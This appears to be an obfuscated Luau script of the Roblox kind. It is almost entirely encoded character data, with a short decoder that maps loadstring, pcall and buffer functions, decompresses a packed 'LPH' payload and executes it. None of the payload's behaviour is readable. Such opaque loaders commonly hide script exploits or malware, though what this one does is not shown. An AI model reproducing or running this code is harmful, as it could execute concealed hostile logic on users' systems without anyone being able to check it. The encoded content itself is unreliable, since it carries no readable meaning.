h:'fsgTfHJYGHKc7+ra(W*]4FDMoA..F0ea<dQxHWa`K_DG`>KNP4EAaVR,+Q/L:J(hal9YRXCVA`oSC@Bz*PZiQ3_DB)*;v-bwfqyUPrMmB<VTW-f4M@cEr0uc@{J\gpw4]*16QT[5inm{yd2W\(ZW]1j^wx<OorY[D<VY]<0j_{gYebW>Tjuc/)EJ<fO7WYM@Wf59j5hNKorh-P;Y4G{e9\Zn*<p*?vOmhmQY(k-4ez-O<uI*f-*,JaOWOMlQ46dDO\AxU(IUZx)u-A.=Wu3.TDM);BM\3wDJJE{B@dW>+ZoEF\W=xcRUrK3*otvR+rTeoojTao^[((98MmoA_Sp,vvxn--Uk]nBYJfM@kU'UPMA`_p[O{VGQQi9\RSg3R^a;3>uY8kEI9/jKB9f53/fU:2vIE2SQ)g23Bwpdl\HWW7j=9tVYeW()T6T3+KtZn<PWHI-P+Yx7aG[`pM_8I67+([_XRD7aGe\=JzGhiA+b{p+rCmMtL4rW?9jjAG9+@],:ueyx>/D@>Q\`HV`'l7G=wBoa-'5x/2b9wB1h-_4K4yT\{L0jKPuDtu.Yr'ny`M3D7+e@)k<<qNIhF0>:9vzI{mf2CZ/@NVEw^(fWxu?neN`6FqKDz?x\/pH9w0cn8)oqfUcRYT(Xs8Jh<(q<Qc_*D?KB46>o6CjyDpmB2Uvkb:.Kb2.jz@`o5Mjd[Ho`w6JqiVDtkSCrKtlzDupWaR]sVOS1Pj[Pv69E*xRiYh8;;mC3me^x_i>z<HrTfYAZo\@hDl`1:Uq_{7Kn[;kezw{`_4j*Ji>UROhlwP6)uR@.33Ist(4a-Nyi[G({B*iFtiewq/:]Zk=B[exfK+cP;hjH\G=lpDWyu,.z0NrE,=_FA?Bx618x'w:D3ciP:s14R9mdt9Ka9i'[OB,HW]lPZ=[:N93FY)it,^UKn{LtGQz]^UnVgAKX_AvV.qSL0(*7@xdVE5pqs<7R(*h/)-?(oOaDVzWak:0x?^1Dr*IO-@LW,1TI,d,_O:jPk=>MiR.p,Cl^;0=mDFyhP^kq]c<07u]PsPfi7Kzfxu8KULL8:eCp6kG]sXyanppj[G_hOV@4T8.IQnxqmAuIlLNDtm1o2D;]=8vK?[/pkCNn<oppH<MRiR79[Hq7kEM(>{KU_-^Lz/t1sX(\+G5L;7M^Xb/[*]-Ujo`*Z`;GL_lRFmA-O77ipTe3tT^\y5=AQ[IxT518UE^nzMY)?M33'JgS\rS:+=I*Rt,9k7c:?=35KS.nwn-XrcQn]CH*Fu_N,dYNXUQ'Sxj8b8)y*OkC_t10*0HW9;(S((?lNkrb>*`;;`1^Sje:r29J/:\j'f3s)uB\YC5hQnW9@;@u>HEW`Fb^9j73VUYqMOGQkgx[HS2Yi*.,HbMZOM[Wza'tlC)sm1sl-\/keHnO8(Su=m:X{'jDA@7d(emK.SvZE?V=t/-rO^_pYR;.yHNTZJ++^QgED28,qm*1Em0N)Ts[M(+@Kk>Cf>\c\^hO*2a@DD)_*RwOa?KJtf2g:;?K-oNfl'pz\8/A:k4dY3?ct;/ZS]2,p{Y>dmPkSb,B/W+Rh@J2,x'GBz5j.PSa7G@B1aZP]L(v:'ZteEt'Ge@m1DCXEc0>b*h;0PS6;)N:VpL/Kn'?UB-HI'_fwDPk9@:>zVoV>RfS[[:J?KkSWFg1SC?=jj^7f.z_i[h+rZSVii.4W5?[4g;B--7Q((nzSx(@p(X>Asfh^:^ZVi7IaV-kQKXeG+Oo]+X6r((X.<ur/y'q>gN^;Q-He1*7TmL]Gqlh69_xRXZYU2RU]NIisoxaRih^eaXAu6otMj*nwRqo76d+j,]RqLeAcAT;*\qN-2NE)lNaFUX9:6yD(w9bS>QV?b'x0.[o=hJ/GeP/G)uIP/RkmU.fj2[vCG;PKnUG<SYy7>oDEZ[ELsRC;FKfY2>\9LQ=NG^l'bBuEtY8.5kS)c<Uyx<_v_<ZT_lzuq4rNN9yP`2@B2h<]c:XY1>>2f@_2;8j58pHC`Bf:ukfCA'A549:Mj?<8egjnGL?7qg3V<>eGMEH<,(:tqX]NQwuHm=AVYo<DLEENsRNJ,t9R4?8kr{iD05X6rI,PhAb(EhguSP?bcw^FS=84G-(2tUi?'/Nk],guc@MM<9B-C+svg..Mp@{)reyf)@Ax{E1N0/2F2G{2aN@p0I@kyeEVY<ucb{Y0kI*r-h./]O5b0BHGRFkXoOy1(rzCEI5>yL2S0{=-p7/kJcf[;[/+(B^FU'KZdc1h6XPQ?-_)'I):Mwcd]\3=5*[43[sq^_[0-/SI^S/?b@4pA(jSjKNk;P[p2I;fL)=A{DKfTglQpD2IMXtrT;H]Zj4P8w.aUfNCQQb<mJz\S5?/JZh**3SoiN2DH5@ZtO;87U;D8UonFEF67OI@z(^(VM*Of8wsl;a@:/1wNRSipcfsebsNGP:Ex*GgMu-<sq=/TYGUuW2FA1a3DGS9.?I5x8mymDIBO01n0c3,tK2WQ_lNH<G0wk8KKpd\7@Ut51D5KNLEy1eMD)RK_lA'D4:tdTl(dq24ER=:pPkmlnxtlXJV]?bSxh[h2RDO.RlsrN,.Q9t3M9+g2({RWLFwDenl-dFmN]VS4Dw9@NV`]<PqP(dIMMDcjFYmL98]T0=K9d4Eb]CKmix2,y]S2b.SHD(c6@.M_(.Jm{mV8nbTT=@x-I.i5d1Acy-Zt[D8CAry:Om63Pv=nhR8[;y?(*lNd0C{y@^)6vFj?sl5Sxo1s{4+5]R:o\/SGY=nbO+nxXaV:lePeENZazbnyjoH1ZVBtG<YN`[dLR?;rGKP?sv3xvdb-0OXq{T.e`ErPg=+^fiSLSgX,*s62m`j0+NIweI<JahqX*mM'=YYP.K@lKSeLN6DEN+J6@w28<qDGN=FisAmHSWqOG@'<*^c01sc`kDQ>=Vj5p;7MSkmX7.7Sb=D4kfUY2kU]wseO+[JNCNv;nbVZv[`pR_Ise67(tQ,?X4]^UKhCI;y+TW@{P>=5j,b)?@]03/s;Y1LKpbbPMGznA(p;^8@yZ0Djb=U8T22TMppw<gL.oj>AbGnZtKl_xC45dRHH1jbq`(JRze>nxYn50H\k?llNZ1=s;hV9LfRL.-q8cpgv_Hj[QNy+DohieLwT,Zw6JoPZFiC]iz'?4iX=7eHRKn*V`Q2S^vRN/cCJ_8wlc?O`uX`p3)kHT42,`eE:X0M7.19y[<x=ILIX?8ZJeQHW6Qy^T8V4);dq5m@,Z?]>f-U:;.{W5C9Y8XbrwzvXW[^:O`vX_`W'mQ*K1bD'09`8H.RHOl6Rp=a6'-2bqm^+FAQ8dXjyV8]xbD5dz^s..`lPpH>@4io*6rLY6uvXXa4:cZKodUShKoq4\[zqgivENEU4m`x92eLJdhhv,9LjHdul:C)(P@/-k-HX61D=e6vhp@SK'ka+5:@`*O;LFk?tR56D<OH^YCu3(\]^7iin9rk'ew3kW5gSxVx^79z>PyM'o;HIi+Iy5faTXA({8t-cJWb+H+k]^s1:fkf]I\VpY[(V(tQYwdw@?=k'8MREE5YbuLg-v`2CRHOZ)>+];49`2fMQ5S9f=24oU6X]yVIY1KSBE3ad-gmHijwYbhw_-CRF**G8Lom1]l8DLCKh:Qt03g@L=+hFQ'7@<q5[9oOuhG_h^43)DIn8q0?^Bu2)*U^=z;V'm'=esYw37/uHqb,v.+/Pu=kX4,XXnvt@K)5[X0[*N)<Gc1Zo[zyZWbC8vsg55s3;uZFKs{x<G03+[H9[o^]^)WGCyQ[O2s8LX^[+*AVpuKDRUIF0dlm+*QeUmpkcb>/qO6dUCs+,;poQB(F:b;bD4D+*ha@Ht3lLeL_^V`ho(u>hF[<Nw)hM>lgxw^rKQofBmIsMcsB(Wwe,^9@Ms3:nEPkkFQ,zC<o-f++DQ[`u8ZdK*fl:C0mI@>VYYv9eiLvF[R,E,xwr'(Pd0n^79[V5n'-+RG;:<0w5OVq/Wnugs9VNGEA.,TFT+GKekU@@sS+DBUaPg?y^bca{*8G>8-d_x`Uf<BHb*gkI^)8DL.b2@R1.J<N+.MCDw{OZJ*AmM2YZ=AhPeffevYC96KlY\g^+:]@@R`EFt=N[('Tohj4<qW?*k;v4qHKT])y*m-(?3sbgm\vg:@uH?O7s:sCWaR9[N]6A1*-Cku6oB/K9Mg^Pmaa7CrEd.T-YyH.v)SNM3:,:'']=],[123]=pcall,l={["%"]="sFYWM",["~"]="5-r3^",[" "]="m=)\\E",["\""]="9p@c/",["$"]="]ThQV",["}"]="Kry2*",["!"]=".`d>Z",["&"]="-aGle",["#"]="7l;./",["|"]="wXW.]"},[101]=assert,[74]=string.sub,[33]=buffer.fromstring,[30]=loadstring,C="[ -&|-~]",[54]=buffer.writeu32,p=function(c,v,h)local b,a,X,Q,J,u,C,p,k,K,U,I,Z,H,L,E,B,M=4,6,64,4,14,4,16,3,3,8,8,8,256,2,32,2048,1024,c[79];local s=0+M(v,0);local n=s*256+M(v,1);local s=n*256+M(v,2);local n=s*256+M(v,3);local s,N,S=n*256+M(v,4),5,4294967295;local function n(V)local e=0;for F=V,1,-1 do S/=2;F=S;S=F-F%1;e*=2;if s<S then else s-=S;e+=1;end;if S<=16777215 then S*=256;F=s*256;N+=1;s=F+M(v,N-1);end;end;return e;end;local function V(e,F)local z,m=e[F],S/E;local f,A=(m-m%1)*z;if s<f then S=f;local m=(E-z)/L;m-=m%1;z,A=z+m,0;else S-=f;s-=f;local E=z/L;E-=E%1;z,A=z-E,1;end;e[F]=z;if S<=16777215 then S*=256;F=s*256;N+=1;s=F+M(v,N-1);end;return A;end;local function v(L,E,s)local N=1;for S=1,E,1 do N=N*2+V(L,N);end;return N-s;end;local L=c.S;local function E(s,N,S)local e,F=1,0;for z=0,S-1,1 do local S=V(s,N+e);e,F=e*2+S,F+S*L[z];end;return F;end;local function s(N,S)local e=1;for F=7,0,-1 do local z=S/L[F]%2;z-=z%1;F=V(N,e+z*256+256);local S=e*2+F;if z~=F then e=S;while e<256 do e=e*2+V(N,e);end;break;end;e=S;end;return e%256;end;local N,S,e,F=c[98](h),{[0]=0,0,0,0,1,2,3,4,5,6,4,5},7,c[89];local z=F(e);for m=0,e,1 do local f=F(767,B);f[0]=B;z[m]=f;end;e=F(11,B);e[0]=B;local m=F(11,B);m[0]=B;local f=F(11,B);f[0]=B;local A=F(11,B);A[0]=B;local j=F(11,B);j[0]=B;local y=F(11,B);y[0]=B;local i=3;local w=F(i);for t=0,i,1 do local _=F(63,B);_[0]=B;w[t]=_;end;i=F(114,B);i[0]=B;local t=F(15,B);t[0]=B;local _,P={},F(7,B);P[0]=B;local r=F(7,B);r[0]=B;local W=F(255,B);W[0]=B;c:W(_,0,B,B,P,r,W);W,r={},F(7,B);r[0]=B;P=F(7,B);P[0]=B;local d=F(255,B);d[0]=B;c:W(W,0,B,B,r,P,d);local D,q,R,T,l,Y,G,O,g,o=c[100],c[115],0,0,0,0,0,0,0,0;while O<h do if V(e,g)==0 then P=nil;if G then P=G;else d=O-0;P=if d==0 then 0 else M(N,d-1);end;F=P/L[5];r,B=z[F-F%1];if g<7 then B=(v(r,8,256));else local c=O-R;B=(s(r,if c==0 then 0 else M(N,c-1)));end;D(N,O,B);G,O,g=B,O+1,S[g];else local c;if V(m,g)~=0 then if V(f,g)==0 then if V(y,g)==0 then c,g=1,if g<7 then 9 else 11;else end;else local h;if V(A,g)==0 then h=T;else if V(j,g)==0 then h=l;else h,Y=Y,l;end;l=T;end;R,T=h,R;end;if c then else g=if g<7 then 8 else 11;local h;repeat if V(W,1)==0 then h=v(W[3],p,U);break;elseif V(W,2)==0 then h=U+v(W[4],k,I);break;end;h=16+v(W[5],K,Z);until true;c=H+h;end;else local h;repeat if V(_,1)==0 then h=v(_[3],p,U);break;elseif V(_,2)==0 then h=U+v(_[4],k,I);break;end;h=16+v(_[5],K,Z);until true;c=H+h;h=c-H;local p=v(w[if b<=h then 3 else h],a,X);if p>=Q then h=p/2-1;h-=h%1;local v=p;p=(2+p%2)*L[h];p=if v<J then p+E(i,p-v,h)else p+n(h-u)*C+E(t,0,u);else end;h=g;g=if g<7 then 7 else 10;if p>=O then g,o=h,1;break;end;R,T,l,Y=p,R,T,l;end;if c<=R+1 then q(N,O,N,O-R-1,c);G,O=nil,O+c;else for v=1,c,1 do v=M(N,O-R-1);D(N,O,v);G,O=v,O+1;end;end;end;end;i=o==1;return N;end,[79]=buffer.readu8,W=function(c,v,h,...)local b=c[85](...);c[48](b,1,b.n,h+1,v);end,[29]=type,[0]=tostring,[98]=buffer.create,[100]=buffer.writeu8,[85]=table.pack,[88]=buffer.readu32,K=[=[LPH/.E5.iFuWik[)?PabBA'\?+=IXx[(ukx8U32cy?V^)?j=])o>_Xz_c0HoZ>AcbHGPhIa/naEk)Q?07vvy_ohjr-ia4QxRcF1F-*8u>A/T:B?,HpdAR^Ds0y?;korg^itU:5aaX*T90cgk<+)YiiI/[OAEX'c\uG;GyZ>rA>uc*KXZFD`SIRu;>L17KH2Y47wAunSB(k.G`Caw@`dQonwmhpbf_UAgs'/L0yaRb3ZT9pmum?ti`CoI>62OQGDEB6u9t89zrBg5;BfLsmYv64bd1tp=QAAq.ugtgy)J0H59J,kX4rDi9Y{M?A?2+3d6Cq2P`MH'2h'q+^rmM>6F?b,wbHG8ixDE5q^1oMguP[\`HoVl^E0bi<yC)j1QRz6a871VtV)v;i49F'qfdE]?(USICjqhSlb-Prwx;i8:@A<l{UK;aH4Zzrg'1?KO*e^hF3fm?@x>-Kk=*V*;_88JTk=lRh_-wqg)?.`>+_qp<0tBRJN)Qaz--wTL5/K@XeJ5^C]tYF>dwV[Md+`u`6X@pKm-g'nguh=I-ufDbGKZ,>e{q28'=S5gC/)MnC4zx`^Re=xi/mp{9VP1z.OqRNOcRiAou4XuWEJt\\/RIvbKo7HtNkIF.r3u:7F7ad]H8:of6u8i\]8>tM..9D.-8<{P]G`ww\ZYl1'BGJc;T>y_lC4`all0<-wo5Z_f]9ug6{fYRay<LRcGu<Z3*Vx=F-/eA,dXg:,hXwCXeRsob^-Z7@xTP?{pJ,J9{DsbS6KCfDb`w9<6@B8zX4d@W6M\SQ[.zipz*sv0DEi/mXF2QukYas{ENl=JCwvx:_2aIaTHZ'@Pd0h9P+Hz-c])Lgo-f\x:J+C*]Y{hH-jxPiiKTcsdoFmXov9gHlfNcZQ-gKj>s0_Q67jRM=mE)C9Dg-tDfVSgjFV02AAw012i`iR6Km>(Utvs=mu7SGsDy,HCpw4oqM:x/i0'xQOCkN4s,akGFU1x/GPMRB;l(4pnjq0ij*whk@QL'?^7ubxew.Wi=12\bP7>Qvy1{TVp9^SGyU(Q@6H8gEns?C:Lq1.HqXJ3ZXA5_;`qmVqp\Y@G3'C*H2Dc48fkh=rJKvTi5j[MA4lID>v`*HerKo1nIKDe959?iDCcEW7VerB]4;L/UO20^Mr'-'AmGK_pOURY_3UuXhT(0+a3i4BX^._)XJGOb6,;N((5e2AFmn8.+PAC(7=vvUB0oTpSy/8ek`Y/BLK3)G*ziYRK8jkkj{M{Q_/m7)BcqFXHC5qSHDNfpOzOC24\Kyy*.wPP=mEc@H>F.U;\v9Whpm:+B(r_al7c+=L.n4gFe4GtEZbK([@^9gZxZ]/i.A6V3ri=9Y[I(gga\avG>ZNqB-j3]x`VnYf8h.`7W4Dvr>q6?dl3UC3N0W;\3DNlv[IV;/{fT->0-.8xzAv2*6Ke>a*L=FVG0.V5lY7FGTjM),G@hjK-1N3T]h(Cab8PO2I/1y-n/1VmtbIwin-D;nAf00'UxAz:N:j6My6[::wpc>nAtd{-H>'aHjt+hQ7'NV`4/ktkfdF?O1<Gt\9(NF2xPzTf:+rQvgC;Xx\d8=U2Dne)AnMix0;QC+P^ti'IFxPHQou?v@wFYwl2/0gIf;iB)g5TdKa.0W,a)3D=]A22wD[Zev1*</A9n/5nQ@TEG0<TevWR0A;g<g/zN]X+)O@HdPF,q^.4H5d`l+TfD_UfI+G1:HAw2)suWBLBqHmK@KbSnPc5kOyZ:H[2Q^8y=[rF7W7'1o97^;XOEwciRuvq1L>Q<[]LFMt5JAeHj_F)e)EEk8OtV0V;2kTUuf^./DHfb3lM9f*)/'K557?KUHe.BQm<r)kqKeGHpH*C@.(wpe2b:puKG8eVk@P`,W.dXH;Lx.gP`7KX=*dbh*OXN@AH^z`E:C/AXB*36k)RNMO8E1oGyR6:,7g)e6TY]>2<nykt(Lv3S`e;VpBb:-O5]dP:]GVV5rl>\GvuO:F.9LE*t;\P>zo;uZXHEoPHV6]2R8wM2)u4=]nx@j1GtKuGI^3DPhZkMI0Uubb6D_dCHtt-f+.trw1POSPm:hV{`5Jd=GDIQ:pVqe43Tdbh7JW=LXU;i@y[V7f0=wuVETB:gfK1?d+ZOtc,g]3GQL\EXykV9EWZ.;SS+sqHy_`amQG34;my7x]rJlw20qy<o^>-w?JFZMa<5NJ\<*bFfDZu.fEW3>zAccb/+]ACUFB{B(_e'2ibgkpaFpp5ya`i`k='7,<z6Hyu+<S*<@wSNGJN5t.]8Wz*Z*q@ORAjfiBwG6O4?Se(Mv)q6.tp?7h8-/Es6md,zZ84(OF<,0T7bsTb*+j.Id_?AvBaWqkX>fm=U7t>1ah+/5u_icNO<{0<GL{yQ`(@v;D.[]Fw+z_pRqC/4H*LG,jh4*gjy75qw0=?M2r\s{+98zhR7ZG\ep:S1s>u:-p]N;JolQr<Mi/q<SS3Pd_)=cYd;[</')hcwc@>i*>>J]+1yW/KNC@4+_EV.-`'g{z?BBrGR<T3bT=9bw=+vz;B4z1A+@{vU.7<(mVSMoIq;hcGq_6[xVCG7\_LGZ5Z6XS>[cO;=TeSOLn<A.)7PY{bRtY@aEvk^piy)Z5CyVRj-QlWsBH>tM4S;Jy5e*.gmTxqkPBYQ[n2a;UfclV(<6{VGJ^?`hL,<ZUU4p6UGu>i825imTh<UgJ),dpr,k9k`nam1m<14{5UY>B<5.ec{a6xH\1:`6>Sc2_[0:g7-*W897nUe8a.mlKRx{lH3^HVTo5*JDEva8XaL=C=J;4(@8y:B'RYymO@ZIkrgPM)LhI/P)*36dF9Zr_-QscOxiFS^{?1B>f4kGyg*x)J(.-^+)w:EA^m.`QhsN;r.j6yV_CSnJA;6E{d</pRL+8h[Z?uR+DiMen?Ix/ccb(5gh5'{:)3j,'T8YN,VOEp1mD2xFpJHA'nWCsh=dtqKqx>?QHiSEqf36]erbCbP1+F4EV\LXjnus@lq:gBw/e5_a9?EiC<p`H17ERP5g?/@Trzp8ZEq\Qu=:^Z3te+lJYju)tID<^9tUEl'C84>)@u9/5l\@DfY\hb>;sREHpI0UAfe=>`)qovLL1YLU.:cokQ=/4{A4`-=cI.CF/tOx3?RPRPWZw]l756'hIf;H5rfwIFH<,\lHU\^fWzK4o*5,@vh^(GIMh56qlLD1nc05>I.hrq8b5\afIk2vs6pw5DI?bp3Hn1u{?4lj6f_1Vd8phrI@dX2(vh4m(81E_sEgGUgm3eCAO\q\VTcu'9u.Mu>]Gsd*3-e64l'_ie]nxPs[N5)6N,VO\EC_^lsA9nq0\<?1p\tmUL{[/)GJ*e]W5?s/05Tl8PSZY@lt<-S5-IJ9A39SWemRiaw1XUOp?ay9F:v1s7GMt:Zjxwv`a3qEi`/fA>D>XdYBZ-SkjBlN{P*fWVB]-mB]5-g3kK)uM8M6VoUNa9EM1ryrKnk9Fa@(>Vpwea1IR,Jd,8c:jI4K;-w05Kck4I+E3v.[XbZ+*?(-)X+A.U.uu-+[_>3Uw,XMQR`Yg5iWn+Zleu]'N52?[ui(9xEr<8q>P;VH<E91n7'TrotSQNk`Og>B6hw_c9^,c4sqwZQ^B(Fz(.335h-l[Kjqd-V>D*mEDt]'phgaON8a8;F,X.la2_bLgy5*cWfIW+Rfv`nKJ`v:ejAc].OWdG3KPSin[{dVupEs,b'WmQXB>Cj9W_:cvWFJ9[fLhM/e41LMW>U9_/YR@3Y.v-bmj^28iUI`vxfXHEBqB-2bA7cF1B:aNI<7/co->XiX@P[g'ezio7U+T(,(E7Kgt_2lz0*/hR]sGo;OFt;Q?7.oLIaX)aAX+8A].)ub.R^gP:Kpt+cw3hJXi-iTOjtXLmxw.4VHKD[;9C@]oP9=4*BXoJaq4Y{d)nM*nk,l@vDD/l4v*PUFx.17Xa@G8OX:4^YV>NSXnnueSin;DWldRTFIoZOmfDCzUk1rRRiuR]vT<A+>X3OY:GPZwP=g>aV*R+G_CGj(`uvx)3'c@AkW\(E901t(XzH?9f_h4@Zn]<RL'u^d9vcQFSf7u\`c=.GsNwgTx.PvDN7/m4d*9zVGQt<\.P<G_6i0O`r*F-kx9>S<NgIzGHXkObjtl[2=bU7M([3gylOTKYai<5V*_@6\w[92,qtPsT5GbpB0Q@kg8CfjZqo6JKcMhE4v0T(+fSeLt[8G?cSiAL]g=+w)Oh@0TT,gZ*WkWVFt;oc_LDZM/C_rTRSAWWKz{nFNI'HpR:a4z1G]VYvT;/TCh=DI:up3>5kHIV+>sv/QI(<hI/y,j`pdBU-yohF*uZ-D:zsl*5Y5HG<H+qtMcML>x;2p2n>QGep^z(yZx8VK:fU1M[g2(dO>?XU)Y/5[ti/l>H.k8?5;/YRahF/dsRmjrbMF*tv6,-d,VG>oLI3=vpF+TOS+i=t^6?AzkXi>m<Aq;B+bAduJo@bdsN7e>J-gt`a?r4XoSwUN=GykAHlF0_D2BBkmB05oxB_Au[DI>Wgs()*GS1g`)+[)NXdqa01@Zu'F)/m+u)y:iojo<U[n.ahpzZNY39sqS=^x,\8\o*pY'=N6ou;JaGvfy(G8c=,+BD(4d:EIjg3QBveTOWwcHE)y\.H)jc7UmTT(44scqGP;yAe*vb>ldq^2+ZavOsvSIDa;TQG@wjl;NJzHi0RZktEN@Y<65W2*8`G=v[sAf?p9e.AyeKC.Pjr[F>oXx4Q@V{DDs<ZScNf?Y'AD,Q/lVm=VRvi7mpQ6cvGs''z1E</2lyO{>w8pPV'e^L?gq?f9fG4J.jx-/]ck(\:aU@,tTb.koJ5)``4JSPPdCz_:x6ql=Och,W'sSv4[F4Va;6({=TY2MX,j4b2+(KPeal+1cai_Qsx/[D]Ed5tt>(=7]c[Jwj<0laLdfcWmoLB0L@AiSA7u7Sz2+U3?RP:Tdt)TQ4P*'e8bol)bfF:>li9<;L3Dnl=`/c6fP*q<{D?FRDdUIX9v.zCoQ594vX_hG,B2lC^\?)<^fYsLi>/I6=x9C3Fc9s[it7{;wYDope4?uq>Qi?Uq?;+mla9DoKK{Y'7D?v31?Y]i^`[2ee,33guAEIRi>nSm2-<(CuhaA2MPU[^O40?\Qgp\LhJ/'`V*IumOLor2c44_nJnIe`?FfMu-3g`v@bSii,ea9laj60\>FlVJS_bT-[_RxaMmH@*'W2Ece/Ac648<JN,w),y8*eBGMrrq.1MMRf{H[,QQnp=NiidVtKIDMS(*yHNPC:P<^ROUhSVUq:/fz]?tXBX2Oh\WaJFh3P8Uds[dT3?MJHcv'U=]PI]NOr667Ytk=Gv98VnlO3(<eL)kt.36KmCGWW]VC_om,zaLT1,2_A=4gVBGi'-3<x1=/=@LN`:iGlC:'][V2jgiv>\;)E-zIa6,)o)/zjYf>f[e5=nI.mh/-`cbj0azx_e4{uy2N[L1vEJsi?j'V,_wS)eVU4i7k/'fkb.t>i?Wo5'OpH2>jsIqU;CEu19gS0o/tt`9:mvW;yXYwkkfU*^L@/c(<tyvWdBsBN]]QUODtW??lw<BFc2YgOYXu6ND`Aaf-_D,zs'gk3QZw6jl=qEzw^CCu<C@_@L;2K-7hJ1Y:owa@@,pjaJg-j<-pf9PP^laJ>@BTVXSNZ>F-A9Vm3(W=z506y>JYY<;H38+M3ggmST'BUKZxu^s@tvGQ@x0J5dKp+LGv9*C()T<zb:9LOI9tORy*0j+IwE5TAA2?6\ZpiH2N^S5k2,Ztjx=Z(.9:U*Y5W`iuQ=,?WR;M7[zI4T3Lp))YNFPFa*`ChZ,4:qAV91]SS^GbmBCpG<Q'NYTKnY41[(J(M1OsS/6,)Zv)uHBD\]mcMbQ*S'N`RZ=8s=+/.`8i-h-\vvPvS^;emCDM'bf=9yuPpTYaR.gK(7S)'*tiuL]V[Uk/k5cpwD(,`tP(T>C(em+u\l=LSgnPS`.zkUUL]aw=9C0:2Z^TjB?8Z+[2IsqPAxLolqe**b,@RZS8_W7UZbzk3+aW=8f0OztCZi8*=yFYkv`U6CQ*SLB=Zczj6x4fL3{5Dc1G-6'B<yS4rKa^b0=]@1V<5Pos4J^Ifgu<NKHbu]:))ZOlr/fj<UAiH:t\8(TwPC@wS*Rw{RNn+[hS7[VpK.o2-oT(NJT[bTO(zR/vaBMq`q>/5_dafW/BB1)@JB.vXnX^TkNrLVA0xS[{8G_hNQv-d.02s*e(@(ovw7OWj-dQzUjFlDpqV(L<j?NrG'd@h5_JL`Br92'ZZV.nKSvA*V.E'?AuR5p(Bk<yE[TvCmBmEa1rNmU+xFvVObdh-Xr,.ccyd7/<Tp<0yhL1U(DAM?/gsi8m.36-8QSpi/o\^P/=VtxQ'?FeD.y:Ow0>\lrPkv4)x29]JRSXE32naUqKX9jQLeF0gSZa?PVScbyYgSM:XO_5yE9\UX:@;nLKxK=;w+m.a`V^;`,<u-@x{\\<Y(Sx[H.+K:w@6GI@H6Vd02ATyZD*RJ_aF*'Lh+Zy28K+'.]QNA{5B*@QdfEvv@SX@wolnV+wK^`Et,960=D;8xX6t3{]u2/E?05W\e4dltrF/l6]doT->pW>S?a?ZT3J5huWq.mxo1[OR?HwuR7q2M?Wqd?Gi[)[MLN*<oX44YwUZfO-Kb,dcGG5Qc^m0G1mc?bHZ1^h,PCKg>pU'R8K]BKxqUKi-6jd2bu3Bj5wT7qgi;oPu@3dKd`6cvcIi4mBv;YURF`U(hCwwP?FQ/Q8s[.n)>^5gBrJ1ESsp:yzuLDcAFWC0=Sg]`K?XMBXS[)_93?Q+OWu/\VN:G,:Wb+YIG<Z3SD,H4pL37R6a8ll4>IYP/A`[Ci6],]>G7_.txP,77Y+VsS<\w^x^`')0@H/SSqU?:N2nn8B)(NKz+3Mlk;7jpx6-aci1I3DX1o9iKw][DR[PZXc/4\X?'*]o0SI9]:IJ/:NH@'sXhi9ydzc+lxxepMUX/Tljl11P06pFR{`MJw@STePdtw8<Lg0o-;Tl/g1LW>>@wHUJVq'K(A\Wi[IU[8K@fcYmBt@9zh;Vu8aL>G=5:AwCHAQWUxIpz(kd,5)hLsxyVv4Flo:?`T:YA2Py<JZm[[V,g]J8ta2d**?]zn<FGHQC9Fklx5HnEc^3d;j11\.;.P..eRVF*Ab<@<)I'fSgY-Ft7L\{)7-EvVG)/K'>63Sj+{{VIVmN.cX=@^0<euP570UlozhaXa81i'8uXD_O_sS,SNxfq^OLQKWai5Q9M(k=PCQo\mRS?^R'wDutu:1Vft+UfT@N=GnL/p7</Z4L.y<)/FL0t0W6.nPhJipmm*LqE1MdAPCk==NcwD;/vdI8-UZ(i9j\@{>8B9o/L?zSn9azh*(ZCO0'Vdbgf<pUQTBCxFj)ZR_;WP\`U5/h->T9T8o]Nx2kw],C4r[VR(XzQkT-Z7oT0-c_1MCX<4rZ;)ht>9wqJ-)nUCpFP_?+[YRD`+^Nt'cBixs[,E;NYKE:*?Svph1{*/'t?I^04Q)A0DY^9I>J159q>X?j_k?N6w-pPL=W\8I?9=o'ni:0;9R[W91^?1HwO*<bH7[]pgNIpHDP@igR(M=9(<G@dtHm*i(u[m1P;nYf+tN{V6LdHP]IU:Gkf1oa2]h{MsPDipQ=3LqPc>i5/wjEeTd5C'\=4?eB.(xN2]Q(k2QZ=X{];vFKFJa5r1<Hn,bRGmCl]tq-V4D)QM^PeuYO7K3y>9OMK<{*HN9WBdA]RUCPH9()1H-:EqwG]RBq@Q(<V(H_X;XR1:=BTf,boC\):b7PC5Y-VL)cQjygA224MD0:k8k3u=Yw{n/I\M^+t-wmH4X.Fu`X).`cIWf4EnGw*R2NUv2f>YjTU^xNg>S:I2TX'k7WdY5;NOB5GZRTB4Go19ap(]WAgL_m4Fq]EhI)4/?=A9P]k/RkQs{:@FWyv'`/6U-xD>KrFh\ROevvb,IHY=2O[>INS0w\)\'qSph;QsDPuaAU7Du=TICEu1hd-PBxD@<l2A6Y{,ug3LfSr(_a/GEL*QBnbpI<7PxYH0tN80KKDD)1Ll,b]*+Kqr-C_F(BV:lf=*<O<x;gs;/_n:3XPRcZ1uS]0=omYrc/6dtsUKi2Ki8,_rl:^wO7]\6Ef*W+7;y;eLAa\uEDq^yf<f[iIX3E[jE)MnwXt,1tV8D10:P;J]v7z0e1EBE:B=bxO^N/d@@X)*Lhwehe*OaG{^JR?*JH<3`wFXroqtD:An=Qw800ah;d4spCb\=X3r'[F'KdE*7.C=OWpWPoIS\<_8)k'^lG?-YQ@5/Fdc`Ga:4TVEb0\xIScva3/Chx`8/:^G<lC'`h'O'YVq*bmAe5;<_Y;p00(.b<nQEFVc5TE8hI9NdEi(7Cv'.-5?gl?p@F>,2p\31Yset=g{KT7z=xTYtg?zQD^.aFC-b^?sF3VH<8H5@Y0irEOD7EUvmBHgeS.ohxOGFB4?_bc4KEUYMyv+*<J_@:AC9YfI6fJUO)1/+*n6Ta2*XTu2MJ0d{<G?(=*=\)eOUUgFN'udQeXtVNYGuADRc1jpmad/H=PVl)h\?(8R^BV.Fp{lG`<j62[3BH^LKr_LqIQ[{2>ZyaXobZl2l4dV]euF;z+SRcm2YW<luBvRVQYR,dur:y]aJ5t;:b_`j+EU5Ds>;t+`87LswbXjbrT<;k-E;u{U:J/Me@L^+ZZ,j:;.`G=AJRa?0m;;E6>k5tP*D0YxhX^[1]igoNgO@5F/J`bP7Tuy3'=0{MfaIv*R>06xfm6'Kk4MQ/DGz]-k8DIQE(A.`mdc(Y@_rQ<EnHf`XTN)(\utYv+uNa28/QkIL?q.A]JHIP6h36hIFO[qtxUl9)WCcTxR.C<6A^=YwEQ+ga6eGUFUoyx<-4(s3B:>05Q/kx3mN*6k2S